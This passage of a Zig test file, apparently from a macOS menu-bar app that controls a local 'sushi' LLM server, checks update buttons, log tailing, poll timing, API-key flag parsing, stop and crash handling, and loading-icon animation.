    const brew = updateButton(&b, .{ .available = true, .latest = "1.5.1", .path = .brew, .command = "brew upgrade sushi" });
    try std.testing.expectEqual(UpdateState.brew_copy, brew.state);
    try std.testing.expectEqualStrings("Upgrade", brew.label);
    try std.testing.expectEqual(ButtonAction.copy_command, brew.action);
    try std.testing.expect(brew.accent and brew.enabled and !brew.closes_menu);
    try std.testing.expectEqualStrings("Copy “brew upgrade sushi”", brew.tip);

    const copied = updateButton(&b, .{ .available = true, .latest = "1.5.1", .path = .brew, .command = "brew upgrade sushi", .copied = true });
    try std.testing.expectEqual(UpdateState.copied, copied.state);
    try std.testing.expectEqualStrings("Copied", copied.label);
    try std.testing.expect(!copied.accent and copied.enabled and !copied.closes_menu);

    const updating = updateButton(&b, .{ .available = true, .path = .server, .busy = .updating });
    try std.testing.expectEqual(UpdateState.updating, updating.state);
    try std.testing.expectEqualStrings("Updating…", updating.label);
    try std.testing.expect(!updating.enabled and updating.spinner and updating.action == .none);
}

test "copied: Copied stays ten seconds, then the command is offered again" {
    try std.testing.expect(copiedNow(1_000, 5_000));
    try std.testing.expect(!copiedNow(1_000, 11_000));
    try std.testing.expect(!copiedNow(0, 1_000));
}

test "update confirm: an update through a server with a model loaded asks first and closes the menu to do it" {
    var b: [96]u8 = undefined;
    const loaded: UpdateView = .{ .available = true, .latest = "1.5.1", .path = .server, .model = "Qwen-X" };
    try std.testing.expect(updateNeedsConfirm(loaded));
    try std.testing.expect(updateButton(&b, loaded).closes_menu);
    var empty = loaded;
    empty.model = "";
    try std.testing.expect(!updateNeedsConfirm(empty) and !updateButton(&b, empty).closes_menu);
    var cli = loaded;
    cli.path = .cli;
    try std.testing.expect(!updateNeedsConfirm(cli));
    var none = loaded;
    none.available = false;
    try std.testing.expect(!updateNeedsConfirm(none));
    try std.testing.expectEqualStrings("The server on port 18801 restarts and unloads Qwen-X; a request in progress is lost.", updateConfirmInfo(&b, 18801, "Qwen-X"));
}

test "update button: an answer older than a minute is dropped when the menu opens, and Check returns" {
    try std.testing.expectEqual(CheckResult.up_to_date, shownResult(.up_to_date, 1_000, 30_000));
    try std.testing.expectEqual(CheckResult.failed, shownResult(.failed, 1_000, 30_000));
    try std.testing.expectEqual(CheckResult.none, shownResult(.up_to_date, 1_000, 61_000));
    try std.testing.expectEqual(CheckResult.none, shownResult(.none, 1_000, 2_000));
}

test "log source: the default file is per port, --log-file moves or turns it off" {
    var b: [128]u8 = undefined;
    const home = "/Users/x";
    const plain = logSource(&b, home, 11250, null);
    try std.testing.expectEqual(LogKind.standard, plain.kind);
    try std.testing.expectEqualStrings("/Users/x/.sushi/logs/sushi-11250.log", plain.path);

    const own = procargs(&.{ "/opt/sushi", "--serve", "--port", "11250" });
    try std.testing.expectEqualStrings("/Users/x/.sushi/logs/sushi-11250.log", logSource(&b, home, 11250, own).path);

    const moved = procargs(&.{ "/opt/sushi", "--serve", "--log-file", "/var/log/s.log", "--port", "9" });
    const m = logSource(&b, home, 9, moved);
    try std.testing.expectEqual(LogKind.given, m.kind);
    try std.testing.expectEqualStrings("/var/log/s.log", m.path);

    try std.testing.expectEqual(LogKind.off, logSource(&b, home, 1, procargs(&.{ "/opt/sushi", "--serve", "--log-file", "off" })).kind);
    try std.testing.expectEqual(LogKind.off, logSource(&b, home, 1, procargs(&.{ "/opt/sushi", "--log-file", "none" })).kind);

    const r = logSource(&b, home, 1, procargs(&.{ "/opt/sushi", "--log-file", "run/s.log" }));
    try std.testing.expectEqual(LogKind.relative, r.kind);
    try std.testing.expectEqualStrings("run/s.log", r.path);
}

test "log source: a --log-file with no value is not one, and the environment after argv is not read" {
    try std.testing.expect(argsLogFile(procargs(&.{ "/opt/sushi", "--serve", "--log-file" })) == null);
}

test "log notice: says which file was looked for and why there is none" {
    var b: [400]u8 = undefined;
    const std_missing = logNotice(&b, 11250, .{ .kind = .standard, .path = "/h/.sushi/logs/sushi-11250.log" });
    try std.testing.expect(std.mem.indexOf(u8, std_missing, "/h/.sushi/logs/sushi-11250.log") != null);
    try std.testing.expect(std.mem.indexOf(u8, std_missing, "--log-file") != null);
    const off = logNotice(&b, 7, .{ .kind = .off });
    try std.testing.expect(std.mem.indexOf(u8, off, "port 7") != null and std.mem.indexOf(u8, off, "--log-file off") != null);
    const rel = logNotice(&b, 7, .{ .kind = .relative, .path = "run/s.log" });
    try std.testing.expect(std.mem.indexOf(u8, rel, "run/s.log") != null and std.mem.indexOf(u8, rel, "relative") != null);
    const given = logNotice(&b, 7, .{ .kind = .given, .path = "/v/s.log" });
    try std.testing.expect(std.mem.indexOf(u8, given, "/v/s.log") != null);
}

test "log tail: the last N complete lines, whatever the file ends with" {
    const text = "a\nb\nc\nd\n";
    try std.testing.expectEqual(@as(usize, 0), tailStart(text, 10));
    try std.testing.expectEqualStrings("c\nd\n", text[tailStart(text, 2)..]);
    try std.testing.expectEqualStrings("d\n", text[tailStart(text, 1)..]);
    try std.testing.expectEqual(text.len, tailStart(text, 0));
    try std.testing.expectEqual(@as(usize, 0), tailStart("", 5));
    try std.testing.expectEqualStrings("\n\n", "x\n\n\n"[tailStart("x\n\n\n", 2)..]);
}

test "log tail: only complete lines are taken, the rest waits for its newline" {
    try std.testing.expectEqual(@as(usize, 3), completeLen("ab\nc"));
    try std.testing.expectEqual(@as(usize, 3), completeLen("ab\n"));
    try std.testing.expectEqual(@as(usize, 0), completeLen("abc"));
    try std.testing.expectEqual(@as(usize, 0), completeLen(""));
    try std.testing.expectEqual(@as(usize, 3), countLines("a\nb\nc\n"));
}

test "log follow: growth appends, a smaller or different file reloads, nothing new is idle" {
    const f: Follow = .{ .offset = 100, .file = 7 };
    try std.testing.expectEqual(FollowStep.idle, followStep(f, 100, 7));
    try std.testing.expectEqual(FollowStep.append, followStep(f, 180, 7));
    try std.testing.expectEqual(FollowStep.reload, followStep(f, 40, 7));
    try std.testing.expectEqual(FollowStep.reload, followStep(f, 400, 8));
    try std.testing.expectEqual(FollowStep.reload, followStep(.{}, 0, 3));
}

test "log trim: the oldest lines go in place once the window holds more than twice what it keeps" {
    try std.testing.expectEqual(@as(usize, 0), excessLines(2000, 2000));
    try std.testing.expectEqual(@as(usize, 0), excessLines(4000, 2000));
    try std.testing.expectEqual(@as(usize, 2001), excessLines(4001, 2000));
    try std.testing.expectEqual(@as(usize, 0), excessLines(0, 2000));
}

test "log scroll: following resumes only at the bottom" {
    try std.testing.expect(atBottom(1000, 1000));
    try std.testing.expect(atBottom(990, 1000));
    try std.testing.expect(!atBottom(600, 1000));
    try std.testing.expect(atBottom(1200, 1000));
}

test "readout: an idle server shows the icon alone, the card keeps the last speed" {
    var t: Tracker = .{};
    t.observe(1_000, .{ .link = .up, .finished_tps = 42 });
    const idle = t.view(.up);
    try expectReadout("", "", idle);
    try std.testing.expect(idle.last.? == 42);
}

test "poll cadence: a second while something moves or the menu is open, slower idle, slowest offline" {
    try std.testing.expectEqual(poll_fast_ms, pollWaitMs(.{ .link = .up, .decoding = true }));
    try std.testing.expectEqual(poll_fast_ms, pollWaitMs(.{ .link = .offline, .menu_open = true }));
    try std.testing.expectEqual(poll_fast_ms, pollWaitMs(.{ .link = .offline, .changing = true }));
    try std.testing.expectEqual(poll_idle_ms, pollWaitMs(.{ .link = .up }));
    try std.testing.expectEqual(poll_idle_ms, pollWaitMs(.{ .link = .unauthorized }));
    try std.testing.expectEqual(poll_offline_ms, pollWaitMs(.{ .link = .offline }));
    try std.testing.expectEqual(poll_offline_ms, pollWaitMs(.{ .link = .silent }));
    try std.testing.expect(poll_fast_ms < poll_idle_ms and poll_idle_ms < poll_offline_ms);
}

test "poll cadence: models are asked each poll until one is ready and while one loads, then every fifth" {
    try std.testing.expect(modelsDue(0, false, false));
    try std.testing.expect(modelsDue(1, true, true));
    try std.testing.expect(!modelsDue(1, true, false));
    try std.testing.expect(!modelsDue(models_every - 1, true, false));
    try std.testing.expect(modelsDue(models_every, true, false));
}

test "poll cadence: the process scan runs each poll until the server answers in full or while the menu is open, else every fifth" {
    try std.testing.expect(scanDue(1, .offline, false));
    try std.testing.expect(scanDue(1, .silent, false));
    try std.testing.expect(scanDue(1, .unauthorized, false));
    try std.testing.expect(scanDue(1, .up, true));
    try std.testing.expect(!scanDue(1, .up, false));
    try std.testing.expect(!scanDue(scan_every - 1, .metrics_off, false));
    try std.testing.expect(scanDue(scan_every, .up, false));
}

test "api key: the server's own --api-key, or the variable --api-key-env names in its environment, last flag wins" {
    try std.testing.expectEqualStrings("s3cret", argsApiKey(procargs(&.{ "sushi", "--serve", "--api-key", "s3cret", "--api-key-strict" })).?);
    const env_key = procargsEnv(&.{ "sushi", "--serve", "--api-key-env", "SUSHI_KEY" }, &.{ "HOME=/x", "SUSHI_KEY=from-env", "SUSHI_KEY_2=no" });
    try std.testing.expectEqualStrings("from-env", argsApiKey(env_key).?);
    try std.testing.expectEqualStrings("b", argsApiKey(procargsEnv(&.{ "sushi", "--api-key-env", "K", "--api-key", "b" }, &.{"K=a"})).?);
    try std.testing.expectEqualStrings("a", argsApiKey(procargsEnv(&.{ "sushi", "--api-key", "b", "--api-key-env", "K" }, &.{"K=a"})).?);
    try std.testing.expect(argsApiKey(procargs(&.{ "sushi", "--serve" })) == null);
    try std.testing.expect(argsApiKey(procargs(&.{ "sushi", "--api-key" })) == null);
    try std.testing.expect(argsApiKey(procargs(&.{ "sushi", "--api-key", "" })) == null);
    try std.testing.expect(argsApiKey(procargsEnv(&.{ "sushi", "--api-key-env", "MISSING" }, &.{"MISSING_NOT=x"})) == null);
    try std.testing.expect(argsApiKey(procargsEnv(&.{ "sushi", "--api-key-env", "K" }, &.{"K="})) == null);
    try std.testing.expect(argsApiKey(procargs(&.{ "sushi", "--model", "--api-key-env" })) == null);
}

test "L-114: argsLogFile takes the last --log-file occurrence, matching server CLI parsing" {
    try std.testing.expectEqualStrings("/var/log/a.log", argsLogFile(procargs(&.{ "sushi", "--serve", "--log-file", "/var/log/a.log" })).?);
    try std.testing.expectEqualStrings("/var/log/last.log", argsLogFile(procargs(&.{ "sushi", "--log-file", "/var/log/first.log", "--port", "12345", "--log-file", "/var/log/last.log" })).?);
    try std.testing.expectEqualStrings("off", argsLogFile(procargs(&.{ "sushi", "--log-file", "/var/log/first.log", "--log-file", "off" })).?);
    try std.testing.expect(argsLogFile(procargs(&.{ "sushi", "--serve" })) == null);
    try std.testing.expect(argsLogFile(procargs(&.{ "sushi", "--log-file" })) == null);
}

test "force stop: a Stop that has not taken after its wait offers Force Stop on the pid it signalled" {
    const sent: StopSent = .{ .pid = 50, .port = 18801, .deadline_ms = 15_000 };
    try std.testing.expect(stopStuck(sent, 18801, 15_000, 50));
    try std.testing.expect(!stopStuck(sent, 18801, 14_999, 50));
    try std.testing.expect(!stopStuck(sent, 18801, 20_000, 0));
    try std.testing.expect(!stopStuck(sent, 18801, 20_000, 51));
    try std.testing.expect(!stopStuck(sent, 18802, 20_000, 50));
    try std.testing.expect(!stopStuck(.{}, 0, 20_000, 0));
    const ours = toggle(.{ .link = .up, .ours_alive = true, .stop_stuck = true }, false);
    try std.testing.expectEqualStrings("Force Stop", ours.label);
    try std.testing.expect(ours.enabled and ours.action == .force_stop);
    const silent = toggle(.{ .link = .silent, .sushi_listening = true, .stop_stuck = true }, false);
    try std.testing.expect(silent.action == .force_stop);
    try std.testing.expect(toggle(.{ .link = .offline, .ours_alive = true, .stop_stuck = true }, false).action == .force_stop);
    try std.testing.expect(toggle(.{ .link = .offline, .stop_stuck = true }, false).action == .start);
    var b: [96]u8 = undefined;
    try std.testing.expectEqualStrings("Port 18801: the server did not stop", stuckNote(&b, 18801));
    try std.testing.expect(stuckNote(&b, 65535).len <= note_title_max);
}

test "stopping: lasts until the signalled sushi is gone, not only until its port closes" {
    try std.testing.expect(stillStopping(15_000, 1_000, .up, true));
    try std.testing.expect(stillStopping(15_000, 1_000, .silent, false));
    try std.testing.expect(stillStopping(15_000, 1_000, .offline, true));
    try std.testing.expect(!stillStopping(15_000, 1_000, .offline, false));
    try std.testing.expect(!stillStopping(15_000, 15_000, .offline, true));
    try std.testing.expect(!stillStopping(15_000, 15_000, .up, true));
    var b: [64]u8 = undefined;
    const s: Server = .{ .link = .offline, .ours_alive = true, .stopping = true };
    try std.testing.expectEqualStrings("Port 12345: stopping", statusLine(&b, s));
    try std.testing.expect(!enabled(s).start);
    try std.testing.expectEqualStrings("Stopping…", toggle(s, true).label);
}

test "watch: an exit sushibar reaped and reported is not then reported as a stop when the poll catches up" {
    var w: Watch = .{};
    try std.testing.expect(!w.observe(18801, .up, 0, false));
    w.reaped(18801, 1_000);
    try std.testing.expect(!w.observe(18801, .up, 1_000, false));
    try std.testing.expect(!w.observe(18801, .offline, 2_000, false));
    try std.testing.expect(!w.observe(18801, .up, 60_000, false));
    try std.testing.expect(w.observe(18801, .offline, 61_000, false));
    try std.testing.expect(!w.observe(18801, .up, 62_000, false));
    try std.testing.expect(!w.observe(18801, .offline, 63_000, true));
    w.reaped(18802, 70_000);
    try std.testing.expect(!w.observe(18801, .up, 70_000, false));
    try std.testing.expect(w.observe(18801, .offline, 71_000, false));
    try std.testing.expect(!w.observe(18803, .offline, 72_000, false));
}

test "watch: the crash badge stays from the exit until a server answers on that port again" {
    var w: Watch = .{};
    _ = w.observe(18801, .up, 0, false);
    w.reaped(18801, 1_000);
    try std.testing.expect(w.crashed(18801) and !w.crashed(18802));
    _ = w.observe(18801, .up, 1_000, false);
    try std.testing.expect(w.crashed(18801));
    _ = w.observe(18801, .offline, 2_000, false);
    try std.testing.expect(w.crashed(18801));
    _ = w.observe(18801, .up, 3_000, false);
    try std.testing.expect(!w.crashed(18801));
    try std.testing.expect(w.observe(18801, .offline, 4_000, false));
    try std.testing.expect(w.crashed(18801));
    w.started(18801);
    try std.testing.expect(!w.crashed(18801));
}

test "note: news goes when the menu opens a minute after it was given, a problem stays" {
    try std.testing.expect(noteKept(false, 1_000, 1_000 + note_kept_ms - 1));
    try std.testing.expect(!noteKept(false, 1_000, 1_000 + note_kept_ms));
    try std.testing.expect(noteKept(true, 1_000, 1_000 + 10 * note_kept_ms));
}

test "quit: plain Quit leaves a started server running and says so; with Option it is Quit & Stop" {
    var b: [160]u8 = undefined;
    const plain = quitButton(&b, false, 0);
    try std.testing.expectEqualStrings("Quit", plain.label);
    try std.testing.expect(!plain.stops);
    try std.testing.expect(!quitButton(&b, true, 0).stops);
    const kept = quitButton(&b, false, 1);
    try std.testing.expectEqualStrings("Quit", kept.label);
    try std.testing.expect(std.mem.indexOf(u8, kept.tip, "keeps running") != null and std.mem.indexOf(u8, kept.tip, "⌥") != null);
    const both = quitButton(&b, true, 2);
    try std.testing.expectEqualStrings("Quit & Stop", both.label);
    try std.testing.expect(both.stops and std.mem.indexOf(u8, both.tip, "2 servers") != null);
    try std.testing.expect(std.mem.indexOf(u8, quitButton(&b, true, 1).tip, "the server it started") != null);
}

test "speeds: one rounding rule in the readout and the card, whole numbers from 100 up" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    for ([_]struct { tps: f64, text: []const u8 }{ .{ .tps = 105.27, .text = "105" }, .{ .tps = 99.94, .text = "99.9" }, .{ .tps = 7.25, .text = "7.3" } }) |c| {
        const h = try buildHeader(arena.allocator(), .{ .link = .up, .port = 1, .model = "m", .decoding = true, .live = c.tps });
        try std.testing.expectEqualStrings(c.text, h.stats[0].value);
        try expectReadout("TOK/S", c.text, .{ .link = .up, .decoding = true, .live = c.tps });
    }
}

test "log new lines: the pill shows once lines arrive while scrolled up, and goes at the end" {
    try std.testing.expect(newLinesPill(false, true, false));
    try std.testing.expect(newLinesPill(true, false, false));
    try std.testing.expect(!newLinesPill(false, false, false));
    try std.testing.expect(!newLinesPill(true, true, true));
    try std.testing.expect(!newLinesPill(false, true, true));
}

test "last model: a 200-byte id round trips through the saved file, a file from before the wider bound loads unchanged" {
    const id: [200]u8 = @splat('x');
    var b: [saved_max_bytes]u8 = undefined;
    const got = parseSaved(formatSaved(&b, 18802, &.{18803}, &id, false));
    try std.testing.expectEqualStrings(&id, got.model());
    try std.testing.expectEqual(@as(?u16, 18802), got.port);
    const edge: [max_model]u8 = @splat('e');
    try std.testing.expectEqualStrings(&edge, parseSaved(formatSaved(&b, 1, &.{}, &edge, false)).model());
    const quoted: [max_model]u8 = @splat('"');
    try std.testing.expectEqualStrings(&quoted, parseSaved(formatSaved(&b, 1, &.{}, &quoted, false)).model());
    const old = parseSaved("{\"port\":18802,\"ports\":[18803,18804],\"model\":\"Qwen-Sushi-STQ-2.75bpw\"}\n");
    try std.testing.expectEqualStrings("Qwen-Sushi-STQ-2.75bpw", old.model());
    try std.testing.expectEqualSlices(u16, &.{ 18803, 18804 }, old.ports.items());
}

test "last model: an id past the bound is refused with a note, never stored cut" {
    const fits: [max_model]u8 = @splat('m');
    try std.testing.expectEqual(Remember.store, rememberModel("", &fits, fits.len));
    try std.testing.expectEqual(Remember.keep, rememberModel(&fits, &fits, fits.len));
    try std.testing.expectEqual(Remember.keep, rememberModel("a", "", 0));
    try std.testing.expectEqual(Remember.too_long, rememberModel("a", &fits, max_model + 1));
    var b: [128]u8 = undefined;
    try std.testing.expect(std.mem.indexOf(u8, modelTooLongNote(&b, 18801), "Port 18801") != null);
}

test "model button: a load running on another port keeps Load off and says which" {
    var b: [160]u8 = undefined;
    const busy = modelButton(&b, .{ .link = .up, .last_model = "Qwen-X", .other = .{ .port = 18801, .model = "Qwen-X" } });
    try std.testing.expect(!busy.enabled and busy.action == .none);
    try std.testing.expectEqualStrings("Load", busy.label);
    try std.testing.expectEqualStrings("Loading Qwen-X on port 18801…", busy.why);
    const gone = modelButton(&b, .{ .link = .up, .model = "Qwen-X", .last_model = "Qwen-X", .other = .{ .port = 18802, .unload = true, .model = "Qwen-X" } });
    try std.testing.expect(!gone.enabled and gone.action == .none);
    try std.testing.expectEqualStrings("Unload", gone.label);
    try std.testing.expectEqualStrings("Unloading Qwen-X on port 18802…", gone.why);
    const none = modelButton(&b, .{ .link = .up, .last_model = "Qwen-X" });
    try std.testing.expect(none.enabled and none.action == .load);
    const long: [300]u8 = @splat('q');
    const cut = modelButton(&b, .{ .link = .up, .last_model = "Qwen-X", .other = .{ .port = 18801, .model = &long } });
    try std.testing.expect(cut.why.len < 90 and std.mem.endsWith(u8, cut.why, " on port 18801…"));
    // The reason the watched server cannot load comes first: a stopped server is not "loading elsewhere".
    try std.testing.expectEqualStrings("Start the server to load a model", modelButton(&b, .{ .link = .offline, .last_model = "Qwen-X", .other = .{ .port = 18801, .model = "Qwen-X" } }).why);
}

test "note: a check replaces an update note and leaves a problem about a server alone" {
    try std.testing.expect(checkReplacesNote(.update));
    try std.testing.expect(!checkReplacesNote(.server));
    try std.testing.expect(!checkReplacesNote(.other));
}

test "note: a server note goes when a server answers on its port again, and only then" {
    var w: Watch = .{};
    _ = w.observe(18801, .up, 0, false);
    w.reaped(18801, 1_000);
    _ = w.observe(18801, .offline, 2_000, false);
    try std.testing.expectEqual(@as(u16, 0), w.takeRecovered());
    try std.testing.expect(!recoveryClearsNote(.server, 18801, 0));
    _ = w.observe(18801, .up, 40_000, false);
    const rp = w.takeRecovered();
    try std.testing.expectEqual(@as(u16, 18801), rp);
    try std.testing.expectEqual(@as(u16, 0), w.takeRecovered());
    try std.testing.expect(recoveryClearsNote(.server, 18801, rp));
    try std.testing.expect(!recoveryClearsNote(.server, 18802, rp));
    try std.testing.expect(!recoveryClearsNote(.update, 18801, rp));
    try std.testing.expect(!recoveryClearsNote(.other, 18801, rp));
}

test "started servers: one that answered on a port that is not watched reads exited, not did not start" {
    var table: [4]Started = @splat(.{});
    table[0] = .{ .pid = 100, .port = 18801 };
    table[1] = .{ .pid = 101, .port = 18802 };
    var out: [4]u16 = undefined;
    try std.testing.expectEqualSlices(u16, &.{ 18801, 18802 }, unansweredPorts(&table, &out));
    markAnswered(&table, 18802);
    try std.testing.expectEqualSlices(u16, &.{18801}, unansweredPorts(&table, &out));
    markAnswered(&table, 18809);
    var b: [160]u8 = undefined;
    try std.testing.expectEqualStrings("Port 18802: server exited (signal 11)", startedExitNote(&b, table[1], .{ .signal = 11 }));
    try std.testing.expectEqualStrings("Port 18801: server did not start (exit 1)", startedExitNote(&b, table[0], .{ .code = 1 }));
    table[0] = .{};
    try std.testing.expectEqual(@as(usize, 0), unansweredPorts(&table, &out).len);
}

test "the loading icon: its first frame is the static icon, the orange sweeps toward the top right and back, and the slot blinks" {
    const svg = @embedFile("icon-loading.svg");
    var buf: [4096]u8 = undefined;
    try std.testing.expectEqualStrings(svg, try loadingSvg(&buf, svg, 0));
    const half = loading_frames / 2;
    for (1..half + 1) |i| try std.testing.expect(loadingFrame(i).orange_at > loadingFrame(i - 1).orange_at);
    for (half + 1..loading_frames + 1) |i| try std.testing.expect(loadingFrame(i).orange_at < loadingFrame(i - 1).orange_at);
    try std.testing.expectEqual(loadingFrame(0), loadingFrame(loading_frames));
    var lit: usize = 0;
    for (0..loading_frames) |i| {
        const f = loadingFrame(i);
        try std.testing.expect(f.white_at <= 1 and f.white_at > f.orange_at);
        if (f.lit) lit += 1;
        const frame = try loadingSvg(&buf, svg, i);
        try std.testing.expect(std.mem.indexOf(u8, frame, if (f.lit) "#39ff6a" else "#1c6b30") != null);
    }
    try std.testing.expect(lit > 0 and lit < loading_frames);
}

test "reading: a prompt's read is the share of its work measured, the restored prefix not counted" {
    // 10,000 tokens, 6,000 restored, 8,000 read: half of the 4,000 to do.
    const r = readOf(.{ .total = 10000, .cache = 6000, .processed = 8000, .time_ms = 4000 });
    try std.testing.expectEqual(@as(u8, 50), r.percent);
    try std.testing.expectApproxEqAbs(@as(f32, 0.5), r.fraction, 1e-6);
    try std.testing.expectEqual(@as(u8, 99), readOf(.{ .total = 100000, .cache = 0, .processed = 99600, .time_ms = 9 }).percent);
    try std.testing.expectEqual(@as(u8, 29), readOf(.{ .total = 100, .cache = 0, .processed = 29, .time_ms = 9 }).percent);
    // A first report with nothing forwarded, a restored-only prefix, no time yet: nothing read.
    try std.testing.expectEqual(@as(u8, 0), readOf(.{ .total = 9000, .cache = 0, .processed = 0, .time_ms = 0 }).percent);
    try std.testing.expectEqual(@as(u8, 0), readOf(.{ .total = 64000, .cache = 40000, .processed = 40000, .time_ms = 0 }).percent);
    // Read to the end is 100; a count past the total never passes it; a count below the cache is nothing.
    try std.testing.expectEqual(@as(u8, 100), readOf(.{ .total = 100, .cache = 0, .processed = 100, .time_ms = 50 }).percent);
    try std.testing.expectEqual(@as(u8, 100), readOf(.{ .total = 100, .cache = 0, .processed = 140, .time_ms = 50 }).percent);
    try std.testing.expectEqual(@as(f32, 1), readOf(.{ .total = 100, .cache = 0, .processed = 140, .time_ms = 50 }).fraction);
    try std.testing.expectEqual(@as(u8, 0), readOf(.{ .total = 100, .cache = 60, .processed = 10, .time_ms = 50 }).percent);
    // A prompt wholly restored reads 100.
    try std.testing.expectEqual(@as(u8, 100), readOf(.{ .total = 500, .cache = 500, .processed = 500, .time_ms = 0 }).percent);
    // No arithmetic wraps at the largest counts.
    try std.testing.expectEqual(@as(u8, 50), readOf(.{ .total = std.math.maxInt(u64), .cache = 0, .processed = 1 << 63, .time_ms = 1 }).percent);
}

test "reading: of several prompts read at once one under way shows before a queued one, then the one with the most left; none without the server's numbers" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    const two =
        \\{"gauges":{"requests_prefilling":2},"sessions":[
        \\{"request_id":1,"phase":"prefill","generated_tokens":0,"prefill":{"total":10000,"cache":0,"processed":9000,"time_ms":4000}},
        \\{"request_id":2,"phase":"prefill","generated_tokens":0,"prefill":{"total":80000,"cache":0,"processed":8000,"time_ms":4000}},
        \\{"request_id":3,"phase":"decode","generated_tokens":12}]}
    ;
    const s = try parseMetrics(a, two);
    try std.testing.expect(s.prefilling);
    try std.testing.expectEqual(@as(u8, 10), s.read.?.percent);
    try std.testing.expectEqual(@as(usize, 1), s.decoding.len);
    const queued =
        \\{"gauges":{"requests_prefilling":2},"sessions":[
        \\{"request_id":1,"phase":"prefill","generated_tokens":0,"prefill":{"total":90000,"cache":0,"processed":0,"time_ms":0}},
        \\{"request_id":2,"phase":"prefill","generated_tokens":0,"prefill":{"total":10000,"cache":0,"processed":9000,"time_ms":4000}}]}
    ;
    const q = try parseMetrics(a, queued);
    try std.testing.expectEqual(@as(u8, 90), q.read.?.percent);
    // A server from before the numbers: prefilling, with no read to show.
    const old = try parseMetrics(a, "{\"gauges\":{\"requests_prefilling\":1},\"sessions\":[{\"request_id\":1,\"phase\":\"prefill\"}]}");
    try std.testing.expect(old.prefilling);
    try std.testing.expectEqual(@as(?Read, null), old.read);
    // A decode row never carries a read.
    const dec = try parseMetrics(a, "{\"sessions\":[{\"request_id\":1,\"phase\":\"decode\",\"generated_tokens\":3}]}");
    try std.testing.expectEqual(@as(?Read, null), dec.read);
}

test "readout: READ over the measured percentage, an ellipsis until the first report, before the speed of a reply beside it" {
    const at = struct {
        fn f(percent: u8) View {
            return .{ .link = .up, .prefilling = true, .read = .{ .fraction = @as(f32, @floatFromInt(percent)) / 100, .percent = percent } };
        }
    }.f;
    try expectReadout("READ", "50%", at(50));
    try expectReadout("READ", "99%", .{ .link = .up, .prefilling = true, .read = readOf(.{ .total = 1000, .cache = 0, .processed = 996, .time_ms = 1 }) });
    try expectReadout("READ", "100%", at(100));
    try expectReadout("READ", "0%", .{ .link = .up, .prefilling = true, .read = readOf(.{ .total = 9000, .cache = 0, .processed = 0, .time_ms = 0 }) });
    try expectReadout("READ", "\u{2026}", .{ .link = .up, .prefilling = true, .last = 9 });
    // A prompt read beside a reply that generates shows, as the filling fish does.
    try expectReadout("READ", "12%", .{ .link = .up, .decoding = true, .live = 42.66, .prefilling = true, .read = at(12).read });
}

test "readout: a read polled again with no new report shows the same percentage" {
    var t: Tracker = .{};
    t.observe(10_000, .{ .link = .up, .prefilling = true, .read = readOf(.{ .total = 16384, .cache = 0, .processed = 4096, .time_ms = 4000 }) });
    try expectReadout("READ", "25%", t.view(.up));
    try expectReadout("READ", "25%", t.view(.up));
    t.observe(14_000, .{ .link = .up, .prefilling = true, .read = readOf(.{ .total = 16384, .cache = 0, .processed = 4096, .time_ms = 4000 }) });
    try expectReadout("READ", "25%", t.view(.up));
}

test "readout: every caption and value fits its six characters" {
    var b: [2 * readout_max + 8]u8 = undefined;
    const reads = [_]?Read{ null, .{ .fraction = 1, .percent = 100 }, .{ .fraction = 0, .percent = 0 } };
    for ([_]Link{ .offline, .unauthorized, .metrics_off, .silent, .up }) |link| for (reads) |rd| for ([_]?f64{ null, 9999.4, 0.04 }) |live| {
        const r = readout(&b, .{ .link = link, .decoding = live != null, .live = live, .prefilling = rd != null, .read = rd, .update_waiting = true });
        try std.testing.expect(try std.unicode.utf8CountCodepoints(r.caption) <= readout_max);
        try std.testing.expect(try std.unicode.utf8CountCodepoints(r.value) <= readout_max);
    };
}

test "the reading icon: green fills the ready fish up to the step read, and each step fills more" {
    const svg = @embedFile("icon-online.svg");
    var buf: [4096]u8 = undefined;
    try std.testing.expectEqual(@as(usize, 0), readingStep(0));
    try std.testing.expectEqual(@as(usize, reading_steps), readingStep(1));
    try std.testing.expectEqual(@as(usize, reading_steps / 2), readingStep(0.5));
    // A step is what has been read: 49.9% is not yet the half step.
    try std.testing.expectEqual(@as(usize, reading_steps / 2 - 1), readingStep(0.499));
    var prev: f32 = -1;
    for (0..reading_steps + 1) |i| {
        const frame = try readingSvg(&buf, svg, i);
        try std.testing.expect(std.mem.indexOf(u8, frame, "url(#fish)") == null);
        try std.testing.expect(std.mem.indexOf(u8, frame, "url(#read)") != null);
        try std.testing.expect(std.mem.indexOf(u8, frame, "#ffe6d8") == null);
        try std.testing.expect(std.mem.indexOf(u8, frame, "#39ff6a") != null);
        const at = readingEdge(i);
        try std.testing.expect(at > prev and at >= 0 and at <= 1);
        prev = at;
    }
    try expectError(error.ReadingIconChanged, readingSvg(&buf, @embedFile("icon-loading.svg"), 3));
}

test "the generating icon: the ready sushi with its slot lit, then dim, at a steady beat" {
    const svg = @embedFile("icon-online.svg");
    var buf: [4096]u8 = undefined;
    try std.testing.expectEqualStrings(svg, try generatingSvg(&buf, svg, true));
    const dim = try generatingSvg(&buf, svg, false);
    try std.testing.expect(std.mem.indexOf(u8, dim, "#39ff6a") == null);
    try std.testing.expect(std.mem.indexOf(u8, dim, "#1c6b30") != null);
    try std.testing.expect(generating_blink_s >= 0.3 and generating_blink_s <= 1.0);
    try expectError(error.ReadyIconChanged, generatingSvg(&buf, "<svg/>", false));
}

test "reading: a prefill object whose numbers are not whole and non-negative is no read, and the rest of the answer reads" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    const bodies = [_][]const u8{
        "{\"total\":-1,\"cache\":0,\"processed\":5,\"time_ms\":10}",
        "{\"total\":100,\"cache\":0,\"processed\":50,\"time_ms\":-3}",
        "[]",
        "\"half\"",
        "{\"total\":18446744073709551616,\"cache\":0,\"processed\":5,\"time_ms\":10}",
        "{\"total\":\"100\",\"cache\":0,\"processed\":50,\"time_ms\":10}",
        "{}",
        "{\"total\":0,\"cache\":0,\"processed\":0,\"time_ms\":0}",
    };
    for (bodies) |p| {
        const body = try std.fmt.allocPrint(a, "{{\"gauges\":{{\"memory_mb\":512}},\"sessions\":[{{\"request_id\":1,\"phase\":\"prefill\",\"prefill\":{s}}},{{\"request_id\":2,\"phase\":\"decode\",\"generated_tokens\":7}}]}}", .{p});
        const s = try parseMetrics(a, body);
        errdefer std.debug.print("body: {s}\n", .{p});
        try std.testing.expectEqual(Link.up, s.link);
